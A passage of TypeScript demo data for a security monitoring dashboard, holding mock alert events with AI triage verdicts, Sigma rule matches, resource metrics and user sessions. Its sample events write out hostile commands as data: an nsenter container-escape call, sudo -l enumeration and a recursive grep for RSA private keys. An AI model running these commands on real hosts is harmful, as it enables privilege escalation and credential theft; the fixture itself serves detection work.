      related_event_count: 1,
      related_events: [
        {
          timestamp: isoMinutesAgo(230),
          process_id: 6100,
          relation: "parent",
          event_name: "execve",
          process_name: "containerd-shim",
          event_id: 59,
          return_value: 0,
        },
      ],
      rule_matches: [],
      steps: [
        { node: "ingest_telemetry", finished_at: isoMinutesAgo(230) },
        { node: "anomaly_scoring", finished_at: isoMinutesAgo(230) },
      ],
      incident_report: null,
    }),
    rawEvent: JSON.stringify(
      {
        eventName: "execve",
        hostName: "k8s-worker-04",
        processId: 6188,
        pathname: "/usr/bin/nsenter",
        argv: ["nsenter", "--target", "1", "--mount", "--uts", "--ipc", "--net"],
      },
      null,
      2
    ),
  },
  {
    id: 9389,
    processid: 5102,
    threadId: 5102,
    parentProcessId: 5088,
    userId: 1003,
    mountNamespace: 4026531840,
    eventId: 59,
    argsNum: 2,
    returnValue: 0,
    sus: 0,
    evil: 0,
    timestamp: minutesAgoMs(280),
    eventName: "execve",
    comm: "sudo",
    hostName: "eng-laptop-12",
    analystStatus: "resolved",
    aiStatus: "completed",
    aiResult: serializeAi({
      status: "completed",
      is_alert: true,
      assessment: {
        kind: "rule_alert",
        label: "Low Sigma Match",
        reason:
          "Repeated sudo -l enumeration from non-admin developer account.",
        requires_triage: true,
      },
      alert: {
        anomaly_score: 0.54,
        model: "cyrexon-iforest-v3",
        timestamp: isoMinutesAgo(280),
      },
      related_event_count: 1,
      related_events: [],
      rule_matches: [
        {
          title: "Sudoers Privilege Enumeration (sudo -l)",
          rule_id: "sigma-lin-privesc-sudol-002",
          evidence: {
            level: "low",
            tags: ["attack.privilege_escalation", "attack.t1548"],
            description:
              "Detects users listing permitted sudo commands during host reconnaissance.",
          },
        },
      ],
      steps: [
        { node: "ingest_telemetry", finished_at: isoMinutesAgo(280) },
        { node: "sigma_correlation", finished_at: isoMinutesAgo(280) },
      ],
      incident_report: null,
    }),
    rawEvent: JSON.stringify(
      {
        eventName: "execve",
        hostName: "eng-laptop-12",
        processId: 5102,
        pathname: "/usr/bin/sudo",
        argv: ["sudo", "-l"],
      },
      null,
      2
    ),
  },
  {
    id: 9388,
    processid: 4290,
    threadId: 4290,
    parentProcessId: 4210,
    userId: 0,
    mountNamespace: 4026531840,
    eventId: 257,
    argsNum: 3,
    returnValue: 0,
    sus: 0,
    evil: 0,
    timestamp: minutesAgoMs(340),
    eventName: "openat",
    comm: "grep",
    hostName: "db-primary-02",
    analystStatus: "resolved",
    aiStatus: "completed",
    aiResult: serializeAi({
      status: "completed",
      is_alert: true,
      assessment: {
        kind: "rule_alert",
        label: "Low Sigma Match",
        reason:
          "Recursive grep search for private key headers across /opt/services.",
        requires_triage: true,
      },
      alert: {
        anomaly_score: 0.48,
        model: "cyrexon-iforest-v3",
        timestamp: isoMinutesAgo(340),
      },
      related_event_count: 0,
      related_events: [],
      rule_matches: [
        {
          title: "Local Credential Pattern Search via grep",
          rule_id: "sigma-lin-cred-grep-keys-008",
          evidence: {
            level: "low",
            tags: ["attack.credential_access", "attack.t1003"],
            description:
              "Detects grep scanning directories for BEGIN PRIVATE KEY or password tokens.",
          },
        },
      ],
      steps: [
        { node: "ingest_telemetry", finished_at: isoMinutesAgo(340) },
        { node: "sigma_correlation", finished_at: isoMinutesAgo(340) },
      ],
      incident_report: null,
    }),
    rawEvent: JSON.stringify(
      {
        eventName: "openat",
        hostName: "db-primary-02",
        processId: 4290,
        argv: ["grep", "-rn", "BEGIN RSA PRIVATE KEY", "/opt/services"],
      },
      null,
      2
    ),
  },
];

export const DEMO_RESOURCES: ResourcesSnapshot = {
  operationalServices: 12,
  monitoredResources: 5,
  metrics: [
    {
      title: "CPU Utilization",
      value: "28%",
      ratio: 0.28,
      detail: "16 vCPU cluster · 2.42 GHz avg",
    },
    {
      title: "Memory Usage",
      value: "54%",
      ratio: 0.54,
      detail: "34.6 GB / 64.0 GB allocated",
    },
    {
      title: "Storage Capacity",
      value: "41%",
      ratio: 0.41,
      detail: "820 GB / 2.0 TB NVMe telemetry ring",
    },
    {
      title: "Network Throughput",
      value: "36%",
      ratio: 0.36,
      detail: "3.6 Gbps / 10 Gbps ingress pipeline",
    },
  ],
};

export const DEMO_SESSIONS: SessionRow[] = [
  {
    id: 101,
    createdAt: isoMinutesAgo(18),
    expiresAt: new Date(Date.now() + 7 * 24 * 60 * 60 * 1000).toISOString(),
    isMine: true,
    user: DEMO_USER,
  },
  {
    id: 102,
    createdAt: isoMinutesAgo(145),
    expiresAt: new Date(Date.now() + 6 * 24 * 60 * 60 * 1000).toISOString(),
    isMine: false,
    user: {
      id: 42,
      email: "s.chen@cyrexon.ai",
      displayName: "Sofia Chen",
      photoUrl: null,
      role: "analyst",
      mfaEnabled: true,
      lastLoginAt: isoMinutesAgo(145),
    },
  },
  {
    id: 103,
    createdAt: isoMinutesAgo(390),
    expiresAt: new Date(Date.now() + 5 * 24 * 60 * 60 * 1000).toISOString(),
    isMine: false,
    user: {
      id: 17,
      email: "m.patel@cyrexon.ai",
      displayName: "Marcus Patel",
      photoUrl: null,
      role: "super_admin",
      mfaEnabled: true,
      lastLoginAt: isoMinutesAgo(390),
    },
  },
];
